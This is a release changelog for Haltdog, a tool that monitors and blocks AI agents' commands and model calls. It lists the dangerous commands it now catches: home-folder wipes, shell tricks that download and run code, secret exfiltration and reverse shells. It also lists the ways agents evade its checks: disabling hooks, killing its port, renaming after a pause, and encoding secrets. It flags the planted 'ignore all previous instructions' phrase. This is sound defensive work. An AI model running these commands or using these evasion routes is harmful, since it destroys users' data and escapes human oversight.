# Changelog

## 0.5.4 (2027-01-02)

### Added

- The agent office no longer calls an agent idle when it can't see it. An agent whose commands the hook checks counts as working, and
  one whose program is open while nothing of it comes through Haltdog says so, with what to do. Claude Code sessions that the Claude app opens
  send their model calls straight to Anthropic: the office and the coverage map now say that, instead of "through Haltdog". Apps that can't be connected
  are shown as not protected.
- Every work computer has a room in the office, with its state: no agents, no report yet, nothing heard lately, or found and not connected.
  Until now a computer lost its room as soon as you marked it as known.
- **Amazon Bedrock is read in all its forms.** `converse` and `converse-stream`, with any model (Claude, Nova, Llama, Mistral
  and the others), and `invoke-with-response-stream` with Claude went through unread, with a notice once a day. Now a
  dangerous tool call in them is stopped before the agent gets it, in the stream too, and budgets, loop stops, costs, the
  personal-ID guard and a customer reply work as with Claude's own API. A stop comes as an error every AWS SDK raises and none
  tries again. A model behind an ARN (an inference profile) works too: its address was sent on wrongly.
- Haltdog says it when Amazon refuses an agent's calls because they are signed with AWS keys: such a signature is made out to
  the address it is sent to, so a call that passes through Haltdog needs a Bedrock API key. `docs/bedrock.md` shows how for
  Claude Code, the Anthropic SDK and boto3.
- **Claude Code on Amazon Bedrock (with a Bedrock API key) or on Google Cloud is connected by `setup`** like any other: its
  calls go through Haltdog and on to the same region, project and key, and `--undo` takes it out. Until now only its commands
  were checked. It is left as it is, with a note that says why, when it signs its calls with AWS keys, names several regions, or
  uses Bedrock's Mantle endpoint or Microsoft Foundry. A stop is answered with 400 there: 403 made Claude Code tell the person to
  sign in at Amazon or Google again.
- **Report cards and their posts in Traditional and Simplified Chinese**, in all three sizes. They are in the language of the
  dashboard, with a switch next to the sizes; a card for Xiaohongshu no longer has to be in English. In the API: `lang=zh-Hant`
  or `lang=zh-Hans` on `/api/v1/reports/summary`, `/reports/incident/{id}/post` and the two `.svg` addresses.

### Fixed

- **Panic stops agents that use their own model too.** Their model calls do not pass through Haltdog (Claude Code started by the
  Claude desktop app, CodeBuddy and WorkBuddy with Tencent's models), so Panic said that all agents were paused while they worked
  on. Now the check before each command refuses everything they want to run until a person resumes, in Watch only too. The same
  for one paused agent or task. It reaches the computers that joined within about 5 seconds, once they have this version: the
  hub signs what it says is paused, and can hold agents back there but nothing else. While all are paused, the dashboard names
  the computers it does not reach.
- In the first minute after a computer started, security events were not sent out although the Pro add-on was on.
- The check before each command leaves a sign of life: its time, its session and the tool's name, never the command. An agent that
  uses its own model does not pass through Haltdog, so until now nothing showed that it was working.
- **A computer with two addresses is one computer** under "Work computers" (cable and Wi-Fi, or two on one card), with both
  addresses shown. It is told by its SSH host key, which SSH shows to anyone who connects; nobody logs in. **Connect** uses
  the address your SSH settings know.
- On a Mac that keeps Haltdog from the local network, the page says so also when one device still answers (a server with a
  shared folder open); 0.5.3 said that there was no other work computer.
- **A paused agent cannot carry on by changing its API as well as its name.** A conversation was told by its opening words and
  the API it used, so one moved from OpenAI's API to Anthropic's under a new agent name went on. It is told by the words
  alone now, also when the system prompt is left out or its spaces differ. The same question given to another agent, with a
  prompt of its own or calling since before, is still no rename.
- **More ways to write a personal ID are found (X09).** A card number with its expiry date or CVV behind it
  (`4111 1111 1111 1111 12/27 123`) was missed, as were cards split by dots; tax file, Medicare and healthcare numbers split
  by `;`, `'`, `\`, `+` or brackets; an old 8-digit tax file number with dots; a label behind the number (`865 414 088 (TFN)`);
  `BSB: 014.002`; and accounts next to ING, BOQ, ubank, Rabobank, Virgin Money, Newcastle Permanent and other bank names.
  The record hides them the same way, with X09 off too. None of 22,142 ordinary files on a computer is newly flagged.
- **Keys and personal numbers behind a character written as its number are found**: `\u000a`, `\x0a`, `\u{a}`, `\012`, `%0a` and
  `&#10;` before or between the digits. They went to the provider and stood in the records in full. The same for the digits
  and letters themselves (`%38`, `&#56;`, `\u0038` or `\x38` for an 8, `%EF%BC%98` for a full-width one) and for codes in codes
  (`%2538`, `&amp;#56;`), and for octal (`\070`) and names (`\N{DIGIT EIGHT}`, `&ndash;`). An invisible or full-width character
  inside such a code no longer hides it, all of HTML's names are known (`&percnt;`, `&ZeroWidthSpace;`), and so are `\U00000038`,
  any number of zeros in front, and a missing `;`. A number run into such a code is found as it stands and as it decodes
  (`&#56865414088`, `&#56;865414088`, `&#x865414088;`). A character in more than eight layers of codes is kept back as it is.
- **Changed default: with personal IDs kept from the model (X09), attachments that Haltdog can't read are refused:**
  images, PDFs, sound and other files that are not plain text, whatever type they say they are. Until now images, PDFs and audio went out with a
  note on the task, other files without one, and with `personal_id_action: replace` they went out even when you had chosen to refuse them.
  X09 itself stays off by default, and this does nothing while it is off. To let attachments through again, switch off
  "Refuse attachments when personal IDs are kept from the model" in Settings > Privacy, or set `personal_id_media: warn` in the
  configuration file (`HALTDOG_PERSONAL_ID_MEDIA=warn` in the environment); `refuse` is the default. With `warn`, a file is still
  refused when a personal ID stands in it as plain text; one in a compressed PDF or in a picture is not seen.
  **In short: with X09 on, an image or PDF whose content can't be read is refused, also one without a number in it; to use
  images, set `personal_id_media` to `warn`.** The refusal itself (403) says why, and how to change it.
- **Two settings that sound alike are told apart**, in the refusal too. `personal_id_media: warn` lets only unreadable attachments go; a
  number that can be read is still refused or replaced. Rule X09 itself set to **Alert only** (Rules page) stops nothing: readable numbers
  go out as well, and you get an alert.
- With rule X09 in Alert only or Watch only, a file that is uploaded (`multipart/form-data`) or sent by itself left nothing on the record. Now the
  task says that it was not checked, or which kind of number could be read in it. The call does not wait for that.
- **A picture, PDF or other file written into the text counts as an attachment**, so it is refused with X09 on (with `replace` too) unless
  `personal_id_media` is `warn`. It went to the model, and the record kept its first letters: `data:application/pdf;base64,...` in any capitals and
  under any type, base64 alone that begins as a PDF, PNG, JPEG, GIF, WebP or Office file does, in lines, for addresses (`-` and `_`), in codes
  (`data%3Aapplication%2Fpdf`) and as hex. Records keep `[file]` in its place. SVG, fonts, source maps, certificates and the short
  examples in manuals (`iVBORw0KGgo...`) are none; an SVG is text, and is read.
- A file sent as an upload (`multipart/form-data`) or by itself is refused with the same explanation as an attachment in JSON, and `warn` lets
  it go; it was refused as "data it could not check" whatever the setting was. The text that can be read in it is looked through either way.
- An attachment whose address is written in capitals (`DATA:application/pdf;BASE64,...`) counts as one. It went to the model although
  attachments were to be refused.
- **A key with a no-break or another wide space in it** (U+00A0, U+202F, U+3000, `&nbsp;`, `%C2%A0` and the like), as a web page or a PDF may break it when
  it is copied, is found and replaced up to its last letter. It went to the provider whole, or without its first part. This is part of
  the default settings (X01). A plain space or a new line inside a key still hides it.
- When X09 checks a request, a random id (UUID) is no IBAN or tax file number any more: about one in 1,000 passed for one, and the call was
  refused. Records are stricter: about one UUID in 80, and some 16-digit references that look like a healthcare identifier, are still masked there.
- Every character Unicode has that shows nothing is dropped before keys and personal numbers are looked for (`U+070F`, `U+1BCA0` and the
  like hid them), and `&amp` and `&AMP` are read without their `;`.
- **A number behind a sign that only looks like the start of a code is found**: `TFN: %865414088`, `\x865414088`, `\123456782` and
  `%4012 8888 8888 1881` went to the provider with X09 on, as did a card or a BSB with `+` for its spaces (`?q=4111+1111+1111+1111`). So
  did a number whose label stood behind a backslash (`\tfn=...`, `\bsb ...`), one with the `&` of its code in a code (`%26#56`) or
  something unseen behind an open code, and a key with an octal letter in front of digits. Found by a test that writes made-up numbers in
  random codes (`tests/test_fuzz_ids.py`; it needs `hypothesis`, and is skipped without it).
- With `personal_id_action: replace`, a number replaced before is known again in a later message however it is coded, a key first sent in
  codes is known in clear, and a number whose first digit stands in too many layers of codes is replaced whole.
- Text in two-byte letters (UTF-16, either way round) inside a file is read to its last character.
- **Connect** on a hub without a network address says so; it answered with an error and left an open invite behind.
- A blocked computer stays blocked under a name in letters that only look the same (`сор` for `cop`).
- `/api/v1/reports/month` answers 400 to a format it doesn't have, as the audit export does. It gave JSON.
- An alert about orders planted in a text quoted a few words of it and masked them after the cut, so half a number could stay.
- With `personal_id_action: replace`, a healthcare identifier in the answer is put back like the other numbers; the agent
  got `[IHI_1]`.
- The record of a stopped command, and its export, hide personal numbers written in the command. Only credentials were hidden.
  A number written with `;` between its digits is hidden there too, though the command is read one piece at a time.
- **A home folder in an unusual place is known** (`/var/home/you` on Fedora Silverblue, `/data/you`, a build server's
  `/var/lib/jenkins`, a Windows profile on another drive). Its keys, sign-ins and personal files were found as `~/.ssh/id_rsa` but not
  written out in full, and deleting the whole folder was not stopped. Haltdog knows the home folder of the account it runs under.
- With X09 on, a body Haltdog cannot read (a form, UTF-16 inside one, base64) is refused also when the check itself fails; it
  was sent on. A key written in UTF-16 inside a form is found with the default settings.
- **Connecting another computer needs no long command any more.** Press **Connect**, open the short address it shows
  (`192.168.1.20:8787/join`) in that computer's browser, and follow three steps there: copy, open Terminal, paste. The
  page and the window on the hub say when it is done. It works for half an hour, for that computer's address only, with a
  code for one computer. Node.js is not needed: the script gets uv, without a password. The network is trusted for that
  half hour, as `haltdog join` over http always did; on a network with strangers use the line under **Other ways**.
- **A computer that had just joined could be blocked at once:** pressing "Do it for me over SSH" in the window whose code it
  had used took that code back, and blocked the computer with it. Now it stays, and a blocked computer shows **Blocked**
  and **Allow again** in Work computers instead of "Not connected".
- Before a Windows computer is connected, the window says that this is for agents in Windows itself, not in WSL or Docker.
- The camera buttons of the 3D office covered the **List** button on a page with work computers.
- **A dangerous command wrapped in others is read however the wrapping is written:** `timeout .5`, `nice -n +5`, `stdbuf --output L`,
  `sudo -ubob`, `eval --`, `bash -c $'...'`, `node -r x -e`, and shortened long options (`rm --recur --for ~/`, `tar --dir=~`).
- **Everything in one tool call is read.** With a command in a call, its other arguments were not looked at: a second command
  beside the first, or lines typed into a shell, Python or a database client that the first one opens.
- A command put together from shell variables (`a+=m`, `declare a=rm`, a variable set twice) and one behind up to 300,000 characters
  of filler before or behind it are found; beyond that the call is held for a person. An 80 KB command took up to 10 seconds to
  check, now about 1.
- More ways to pack a private folder are seen: after a plain `cd`, `cd -- ~` or `cd -P ~`, and with `tar czfC`, `--append` and
  `--update`. A skill's file with hidden code is found behind `/usr/bin/sudo`, `node -r`, `cd --`, or after many other commands.
- A payment or an order by a tool named `PLACEORDER`, `placeOrder2` or with invisible signs in its name is stopped like `place_order`;
  a `git_checkout` is none. A force push of `HEAD~0` asks, as one of `HEAD` does, and a file address encoded many times over is read.
- An answer fetched later (`GET /v1/responses/{id}`, how a background answer is followed) is checked for dangerous tool calls. Its cost
  is not counted yet.
- While all is paused nothing goes out, `OPTIONS` calls included, and a pause of the agent or project named in the address holds also when
  the tool sends another name in a header. Two agents of one project that hand the same conversation back and forth with new words
  each time are stopped, as they were without a project.
- **A paused agent cannot carry on** under a name that looks the same (a different hyphen, invisible marks, letters of another
  alphabet), by leaving its system prompt out or adding one under the name of an agent seen before, or from a bot with a
  customer reply to one without. With `fail_open` on, a paused agent or project stays paused also when Haltdog's own check
  fails, and the answer is read then too. While paused, only addresses that really look something up are let through.
- With `personal_id_action: replace`, a number written with odd separators once and plainly the next time gets the same placeholder;
  the plain one went to the model. Separators used in Chinese and Japanese text and line breaks are known too.
- An answer from a provider that is not strict JSON (a byte order mark, two objects in one, loose stream lines) is read for tool
  calls, and a compressed Amazon Bedrock stream as well.
- Fewer wrong stops: a lead agent that hands different work items to others in turn is no "ping-pong" (C1); a date or a year is
  not a Medicare, tax file or business number; `amount` in a tool that has nothing to do with money is no payment, while more names
  for an amount are known in one that has.
- **The live demo can be run again.** A second run of the same scenario was refused at once, as the task the first one left stopped
  still held it; after three runs its agent was paused as well. When everything is paused or a budget is used up, it says so. Its figures now agree with the task page and the report card (the
  answer that held a refused command was paid for too), the result fits one laptop screen, and a reload keeps it.
- A report card and its post say **Simulated demo** when they come from the demo, and the weekly card, its post and the badge leave
  the demo's stops and made-up money out. A card's description no longer ends in the middle of a bracket.
- `haltdog demo` in a terminal shows the whole reason of a stop, and what was saved in the simulation instead of a separate estimate.
- Commands and paths in the dashboard's sentences are shown as code instead of between backticks.
- A NAS or a router stays one when a port answers slowly, instead of turning into a work computer.
- The router is not listed as a work computer when its DNS port does not answer.
- Names the router knows are shown also when it answers name questions over UDP only; a name it makes out of the address
  (`192-168-0-67`) counts as none.
- Personal numbers and keys are found also when they are split by a line end other than `\n` (a lone carriage return, U+2028, U+2029), by
  a sign that only looks like a space (the empty braille cell and others) or by a combining mark of any script (up to Unicode 17, which
  Python 3.15 knows); behind `&Amp` in any capitals; and behind a code whose digits run into them (`&#0865414088`, `&#568865414088`, `%38ghp_...`).
  More digits in front than any code has are no hiding place either (`&#123456865414088`, `&#0865.414.088`), nor are many signs between a label
  and its number (`TFN &amp;&amp;&amp;...`).
- A number in pieces is found: at the end of one message and the start of the next, in the parts of one message, a document and the text
  behind it, or the arguments of tool calls, with blanks or unseen characters where it is cut. With X09 on that call is not sent,
  with `personal_id_action: replace` neither. It counts only with its label (tax file number, Medicare, card ...), as short answers
  full of digits follow each other all day. A key cut in two like this has both halves replaced, with the default settings.
- A labelled card number split by dots, tabs or line breaks, and a BSB behind `;`, brackets, a tab, a line break or a code with a blank in front, are
  found. The title of a task hides them too.
- A healthcare identifier written in one piece right behind "reference", "order", "tracking" or "invoice" is taken for what it says it is
  (one in ten such 16-digit numbers has the right check digit); with a word about health near it, or in groups of four, it still counts.
- A text with more than 5,000 numbers glued to such codes is refused while X09 is on, as it can't be read in every way in good time. So
  is a text that takes too long to check: each look at it (reading, looking for numbers, replacing them, looking for keys) has 3 seconds of the
  processor's time, so the whole call can take longer than that before it is refused (2 MB made to be slow took up to 15 before). With X09 off
  such a text may still go out; only one with a key in it in clear is held.
- With `personal_id_action: replace` those looks no longer share one limit, and pages without a digit in them are passed over: an ordinary text
  of 2 MB is replaced and sent. A conversation of 5,000 short messages that are only numbers takes a quarter of the time to check.
- A refusal names what it found in proper English ("bank account details", "an Individual Healthcare Identifier").
- `scripts/benchmark_redaction.py` measures how well numbers and keys are found and hidden, on made-up examples in 16 ways to write them
  (`docs/benchmarks/redaction-v0.5.4.md`). It is no independent check: our own generator makes both of its sets, the second with a seed
  taken from the hash of the rules' source. It passes with up to 0.5% missed. The source package holds `scripts/` and `docs/`, and there is a `NOTICE`.
- Keys and personal numbers are looked for only where a text can hold them, which takes about half the work out of this release's longer list
  of patterns. A large text made only of codes (`%0a`, `&#1`) still takes about twice as long as in 0.5.3.

### Known issues

- There is no audit report in PDF: `/api/v1/audit/export?format=pdf` answers 400. Take the evidence bundle (`format=bundle`), open
  its `summary.html` in a browser and print that to a PDF.
- Australian business and company numbers (ABN, ACN) are public: they are not refused or replaced.
- Very large texts can be refused only because checking them takes too long, on a slow computer or when they are full of numbers and codes.
- With X09 on, an image or PDF without any personal number is refused too, and with `personal_id_media: warn` a number in a
  compressed PDF or in a picture goes to the model unseen. Reading the text of PDFs is planned for 0.5.5.
- Not every way to write a number or a key is read. Known to be missed: **a key (`ghp_...`, `sk-...`) with an ordinary space or a line break in the
  middle; plain text packed as Base64, with a number or a key in it**; a number in several kinds of codes at once with a stray sign in front of it,
  now and then; a picture's base64 broken up by blanks every few letters; anything compressed; `=38`, and the ways CSS, Ruby and Java write a character as a
  number; and the parts of a number sent in separate tool results without its label next to them.
- A card number split by dots without a label (`453.2015112830366`) looks like a decimal number and is not counted.
- A file given by its address or id (`image_url` with an `https://` address, `file_id`) is not counted as an attachment.
- The example key of Amazon's own manuals (`AKIAIOSFODNN7EXAMPLE`) is let through on purpose.

## 0.5.3 (2026-12-29)

### Added

- **Haltdog finds the computers on your network by itself.** On a hub started with `--lan` it looks every half hour which
  Macs, PCs and servers are there, what they are called and which AI tools answer on them (Ollama, LM Studio, OpenClaw,
  Open WebUI, a model server), and tells a computer whose agents go through Haltdog from one whose agents don't. They are
  in the Agent office under "Work computers", with a notice the first time. **Connect** gives one line to run
  there, with the hub's address and a code for one computer in it. No password is tried, nothing on another device is
  changed and nothing leaves the network; `find_computers: false` or the switch there turns it off. New in the API:
  `GET /api/v1/computers`, `POST /api/v1/computers/look`, `PUT /api/v1/computers/{key}`.
- **How many AI agents run on this computer now**, in the same place, with or without `--lan`: an app counts once however
  many windows and helper processes it has, a command line agent once for each session. AI containers in Docker and the
  Linux systems in WSL are listed there; Haltdog changes nothing in them.
- **The first start does the whole setup.** `npx haltdog`, typed at a computer where Haltdog has never run, now starts it
  at login, connects the agents it finds and opens the dashboard. `haltdog run --no-setup` only runs it in the window.
  A script, a container, an SSH session, or a start with a port, a host or `HALTDOG_*` settings of its own is as before.
- **Every agent that setup, join or Haltdog itself connects is tested at once,** and one that fails gets its settings back
  on the spot; the others stay connected.
- **`haltdog join` is typed once and never again.** A small helper stays on that computer (it starts at login, listens on
  no port): every 10 minutes it connects agents installed since, tells the hub how many AI agents run there (names and
  numbers only), and finds the hub again when the router gave it another address. The hub first proves that it is the one
  that was joined, and it can't tell the other computer to do anything. `join --undo` removes all of it; `join
  --no-service` leaves no helper. New: `haltdog helper --once`, `POST /api/v1/machines/report` and `/machines/prove`.
- **Connect another computer with one click, over SSH**, where this computer can log in with a key already
  (`POST /api/v1/computers/{key}/connect`). Only for the computer whose button was pressed; no password is tried and an
  unknown host key is refused.
- **AI tools Haltdog has no code for are connected by themselves too:** Gemini CLI, Qwen Code, OpenCode, Goose, Aider,
  Continue, Docker Agent, AingDesk and Enconvo, where their settings take an address. In this order: what worked here
  before, a recipe of Haltdog's own, an address of a known model maker in the settings, and last **an AI model of yours**
  that is asked, one address at a time, whether it is a model's and which protocol it speaks. The model runs on this
  computer (Ollama, LM Studio) unless you choose a cloud one and give a key (`ai_help: local | cloud | off`). It sees the
  names in a settings file, never a value or a key; Haltdog changes only an address that stands there already, adds no
  setting on a model's word, and checks that nothing else changed. The tool's own calls decide:
  the first one answered makes it a rule for next time, three that fail put the file back. The rules that stop an agent
  use no AI. New: `GET /api/v1/ai-help`, `POST /api/v1/ai-help/{tool}/connect` and `/undo`.
- **Agents with their settings in another folder** (`CLAUDE_CONFIG_DIR`, `CODEX_HOME`, `OPENCLAW_STATE_DIR`,
  `COPILOT_HOME`, `CODEBUDDY_CONFIG_DIR`, `HERMES_HOME`) are found and connected there, a second account included.

- **Orders planted in what an agent reads (X16).** A web page, file, mail or tool result can talk to the agent instead of to
  you. Haltdog now tells you when one holds a message in letters people can't see (Unicode tag characters, variation
  selectors, zero-width bits), "ignore all previous instructions" next to an order to act or to keep quiet, or an order to
  pass on a key without telling you. It is an alert, not a stop; what the agent does next is judged by the other rules. It
  reads what comes through the proxy, not what only the command hook sees.

- **Gemini CLI and Qwen Code have their commands checked also when you are signed in with an account** and their model calls
  can't be sent another way: setup adds the hook, and the coverage map says what is covered. Tried with the real programs.
  `haltdog hook` reads Codex's hooks too, where a call that needs a person is blocked, as Codex can't ask there.

### Security

- **On Windows, a command with a Chinese letter, an accent or an emoji in it could pass the hook unchecked.** Python read
  the event in the computer's old code page, could not, and an event that can't be read passes. It is read as UTF-8 now.
- **On Windows, Claude Code's hook may never have run.** Claude Code gives the line to Git Bash, which drops the backslashes
  of `C:\Users\...\haltdog.exe`; the hook was then not found, and a hook that isn't found lets the command go on. Calls that
  go through Haltdog were checked there all the same. The path is written in a form Git Bash and PowerShell both read, with the
  short name of a folder that has a space, and the self-check puts right what an earlier version wrote.
- **A command padded with a megabyte of filler could outlast the coding tool's ten-second wait for the hook** and then run
  unchecked. Over 300,000 characters the beginning and the end are checked, and a command that long waits for you.
- An agent that sets `disableAllHooks`, Gemini CLI's `hooksConfig` or Codex's `features.hooks`, in a project's settings too, or that
  takes the hook out of Gemini CLI's or Qwen Code's file, has to ask (X10). The self-check says so when a tool's hooks are off.
- **A whole folder of yours leaving this computer asks first (X11):** your home folder, Documents, Desktop or Downloads packed
  and uploaded, or copied with `scp`, `rsync`, `aws s3`, `gsutil` or `rclone`. A project inside them passes.
- Commands only a Mac has: erasing it with its own installer or `asr`, deleting a user, AppleScript that deletes everything in
  an app, runs as administrator, asks for a password in a window of its own or runs code in your open pages, turning off
  XProtect, the firewall or updates, trusting a new certificate, automatic login, remote control, and a DNS server or proxy
  of someone else's.
- **A full disk no longer gets in the way of a stop.** The Panic button stopped every agent but answered with an error, calls
  went unrecorded without a word, and after a restart Haltdog did not start at all, which cut every connected agent off from
  its model. Now stops, pauses and switches hold at once, what can't be written waits in memory (up to 5,000 calls) and is
  written when there is room, Haltdog starts on a copy in memory, and the dashboard, the self-check and your phone say so.
- **A connection that died while a model was thinking is noticed in about 90 seconds**, not after ten minutes: the laptop slept or
  changed networks, or a router forgot a connection that said nothing for a while. Haltdog now keeps its connections to model
  makers alive the way their own libraries do.
- **On a hub started with `--lan`, a request without a password can no longer be of any size** (64 KB at most; it could fill the
  computer's memory), and a request that is refused is no longer sent back in the answer, where a password in it would show.
- **Settings that go on working after the agent is done ask first, however they are written (X13, X14):** the file tool of a
  coding agent was judged by its place only. Now: a coding agent that never asks again (Claude Code, Codex, Gemini CLI, VS
  Code), git or SSH that runs another program or fetches from another server, a web address sent to another one in the hosts
  file, `sudo` replaced by an alias, a command that runs when a folder is opened, code loaded into every program.
- **The same command written another way gets the same answer.** Every case of the golden set was tried in 43 other forms.
  0.5.2 let these through: `psql -c "DELETE FROM users"` (double quotes and no semicolon), `mongosh --eval "db.users.drop()"`,
  a cloud or database program by its full path (`/usr/bin/aws iam delete-user`), after `ssh host`, in `docker exec` or
  `kubectl exec`, or through `pnpm exec`, and a download into Python with `&& ...` behind it. No longer stopped by mistake:
  `cat hooks.json > out.log`, `X=$(scp host:.env .)`, `mkfs.ext4 disk.img >/dev/null`, `DELETE FROM "users" WHERE "id" = 3`.
  Arguments a model made into JSON twice, and arguments given as text, are read like the object they hold.
- **Windows commands as other programs start them:** `cmd /c "sc stop WinDefend"`, `powershell Stop-Service WinDefend` without
  quotes, `@netsh ...` in a batch file, `C:\Windows\System32\format.exe`, `& { ... }` and `try { ... }`.
- **A Postgres server that is down** no longer loses the alert and the record of a stop made meanwhile, and a page of the
  dashboard says why it is empty (503) instead of failing with an error. Tried with a real Postgres 16.
- Deleting saved passwords (1Password, Bitwarden, LastPass, pass), virtual machines of seven more programs and Hugging
  Face repositories asks first (X04).
- **What a file edit writes is read from every coding tool.** VS Code and Copilot (`newString`, several files in one call),
  Windsurf (`ReplacementChunks`), Cline and Roo (SEARCH and REPLACE blocks), Continue, Serena, the filesystem server and
  unified diffs name it differently; a script or a setting written with them was not looked at.
- **A key read, or a whole folder deleted, by any tool.** `view_file(AbsolutePath=...)`, `str_replace_editor(command="view")`,
  a list of files, `copy_file` and `filesystem(operation="delete")` passed, because only some names for a path were known.
- **A web request made by a tool is read as the `curl` it equals.** `http_request(method="DELETE", url="https://api.github.com/repos/...")`
  and the like deleted a repository, a cloud project or a DNS zone unseen. Making a repository public through the API
  (`curl`, `gh api`) asks first too.
- **A key on a line of its own.** In a message, an issue or a file sent by a tool, a key or token right after a new line was not
  seen, and was kept unmasked in the dashboard's records on your computer. Files written to GitHub or GitLab, Telegram messages
  and web searches are now read for keys too. The same for card numbers, IBANs and Hong Kong identity cards sent to a model.
- **`make clean`, `just clean`, `npm run clean`, `pytest` and `pip install .` are read as what they run:** a line in the
  Makefile, the justfile, `package.json`, `conftest.py` or `setup.py` that wipes your home folder or the system is refused.
- Windows and Microsoft 365: deleting a user, a group, a mailbox, a site, a virtual machine or a disk with PowerShell asks.
- **Claude at Google (Vertex AI) and at Amazon (Bedrock's `invoke`) is read** when a provider of yours points there: the path does
  not say `messages`, so its tool calls went by unread. Bedrock's `converse` and its streams have a form of their own that
  Haltdog does not read; it now says so once a day for each agent instead of looking protected.
- Tool calls in answers of an unusual shape are read: a gateway that sends a whole message in one stream event, a plain JSON answer
  labelled as a stream, `function_call` in a Gemini answer, and Ollama's own API behind a provider of another kind.
- **OpenTofu and Terragrunt are read like Terraform, Podman and nerdctl like Docker, OpenShift's `oc` like kubectl:**
  `tofu destroy -auto-approve` passed before. Whole databases, clusters, sites
  and accounts deleted with Alembic, Knex, Sequelize, dbmate, goose, golang-migrate, WP-CLI, Drush, Magento, Bench, Helmfile, SST,
  kops, Podman, Multipass, Vagrant, RabbitMQ, NATS, Consul, the Stripe, Auth0, Okta, Fly and Salesforce CLIs ask now, and
  `curl -X DELETE .../logs-*` on Elasticsearch is stopped.
- **More saved logins are private (X11):** those of rclone, PostgreSQL, MySQL, Vault, Cargo, RubyGems, Composer, Kaggle,
  Hugging Face, Databricks, Snowflake, Oracle Cloud, DigitalOcean, Fly, Railway, Netlify, Vercel, Wrangler, Supabase, the
  Stripe CLI, GitLab's, Gemini CLI, Qwen Code, OpenCode, sops and the Linux keyring; `/etc/shadow`; and the sign-in that Slack, Discord
  and Teams keep. Also with `docker cp`, `kubectl cp` and `rclone copy`. Writing one (`cat > ~/.npmrc`) no longer asks.
- **Recording the camera, the microphone or the keyboard asks first (X11).**
- A credentials file posted into a GitHub issue (`--body "$(cat .env)"`), sent by Perl, PHP or inside `ping`, or put in a
  folder a website hands out (`public/`, `static/`) is found (X06, X12).
- **More of what can stand around a command is read through.** `{ ...; }`, `( ... )`, an `if`, a loop, a function, a
  command over several lines (`psql \` and `-c 'DROP ...'` on the next), a setting in front (`AWS_PROFILE=prod aws ...`),
  `env -i`, `uv run`, `poetry run`, `op run --`, `strace`, `systemd-run`, `busybox`, and a command handed over as text:
  `su -c '...'`, `xargs sh -c '...'`, `tmux send-keys '...'`, `npx -c '...'`, `out=$(...)`, `echo '...' | sh`, and
  `os.system("...")` or `execSync("...")` in a line of Python, Node, Perl, Ruby or AppleScript.
- **Connectors (MCP) that delete something big ask first (X04).** `delete_project`, `delete_repository`, `drop-collection`,
  `flushall`, `terraform destroy` as a tool and the like went through, as they carry no command to read. Haltdog now reads
  the tool's name and what it acts on: a whole database, project, repository, bucket, server or account waits for you;
  deleting one file, row, event or message does not. A whole home folder is refused, as `rm -rf` is. The same goes for
  `doctl`, `wrangler`, `az`, `firebase`, `hcloud` and other clouds' command lines.
- **A connector that makes a repository, bucket or file public** asks first, as `gh repo edit --visibility public` does (X12).
- **A key in a GitHub issue, pull request, release or gist** made with `gh`, or in a file a connector pushes, is stopped (X06).
- **Python and JavaScript an agent writes and runs on the spot are read as the commands they equal** (a notebook cell, a
  `run_code` tool, `python3 -c`, `node - <<EOF`): `shutil.rmtree(Path.home() / "Documents")`, a loop that deletes every file
  under a home folder, reading a key with `read_text()`, `cur.execute("DELETE FROM users")`, `prisma.user.deleteMany()`,
  `boto3` deleting a bucket or a database server, and `exec()` of code just downloaded or unpacked from base64. The folder is
  followed through variables and joined parts. A program file (`python wipe.py`, `uv run wipe.py`, `node wipe.js`) is read
  before it runs too, for wiping a whole folder of yours or running code it downloads; dropping a table there is left alone.
- **More ways to switch Haltdog off ask first (X10):** ending whatever holds its port (`kill $(lsof -ti:8787)`, `kill-port`),
  a firewall rule on that port, removing or replacing the `haltdog` program, its startup file, or reading a joined
  computer's key (`joined.json`).
- **A command handed over in pieces, or inside another call, is put together first:** `git_push(force=True, branch="main")`,
  `git_reset(mode="hard")`, `docker_volume_rm`, `kubectl(args=["delete", "ns", "prod"])`, `run(program="rm", args=[...])` and
  the calls in a batch tool.
- **A key file handed to a tool:** uploading, attaching or sending `~/.ssh/id_rsa` or `~/.aws/credentials` is stopped (X06), and
  opening one through `file://`, `read_many_files` or a search asks first (X11). So is a page's login cookies sent elsewhere
  by a browser tool.
- **SQL:** `UPDATE ... WHERE 1=1`, `MATCH (n) DETACH DELETE n`, `DROP KEYSPACE`, a program started on the database's computer
  (`COPY ... TO PROGRAM`, `xp_cmdshell`), full power for an account (`SUPERUSER`) and access for everyone ask first.
- **`curl -X DELETE` on a whole repository, project, zone, server or database** at GitHub, Cloudflare, DigitalOcean, Supabase,
  Vercel and others asks first, as their command lines do.
- **More folders a person can't get back** are kept whole: `~/Library/Application Support`, iCloud Drive and Google Drive,
  `~/Downloads`, `AppData` (refused), and `~/Projects`, `~/code`, `~/.config` and the like (asks first). So do `zpool destroy`,
  `vgremove`, `userdel -r`, `typeorm schema:drop`, `flyway clean` and `prisma db push --accept-data-loss`.
- **Dangers spread over more than one program:** `find ~ | xargs rm -rf`, `find ~ -exec shred`, a loop that removes what `ls ~`
  lists, `fd . ~ -X rm`, `rimraf ~`, a download that passes through `tee` or `sed` on its way to a shell,
  `python3 -c "$(curl ...)"`, a text unpacked by `xxd` or `rev` into a shell, and names only the shell can read
  (`$'\x72\x6d' -rf ~`, `/bin/r?`). A shell on this computer handed to another one (a reverse shell) asks first (X13). So do
  the firewall switched off with `pfctl -d`, Time Machine or Windows recovery switched off, `aws kms schedule-key-deletion`,
  `aws route53 delete-hosted-zone`, `bq rm -r`, `etcdctl del --prefix`, `vault secrets disable` and `redis-cli --scan | xargs redis-cli del`.
- **A container that opens a folder of this computer:** `docker run -v ~:/data alpine rm -rf /data/*` is read as `rm -rf ~/*`, and
  `--privileged -v /:/host` asks first. So do more programs that delete storage, clusters, queues and databases (`mc`, `s3cmd`,
  `rclone delete`, `az storage`, `gcloud ... delete`, `aws eks|ecr|lambda|logs|sqs`, `argocd`, `kafka-topics --delete`,
  `mongorestore --drop`), `git stash clear`, deleting an SSH or GPG private key, a whole drive under `/mnt`, `npm unpublish`, a file
  put on a public site (`transfer.sh`, `0x0.st`), your home folder served on the network and `ssh -R` back into this computer.
- **What connectors do in your name asks first, as the command line does:** a mail filter that forwards your mail to someone
  else, a door unlocked or an alarm switched off (Home Assistant), an entry read from 1Password or Bitwarden, a new API key,
  an administrator added, a second sign-in step or a branch protection taken off, a deploy to production, a contract signed,
  cryptocurrency sent, a whole calendar, channel or search index deleted.
- **A file that runs by itself later** (`.zshrc`, a git hook, `.vscode/tasks.json`, npm's `postinstall`) asks first when what is
  written there downloads something and runs it (X14).
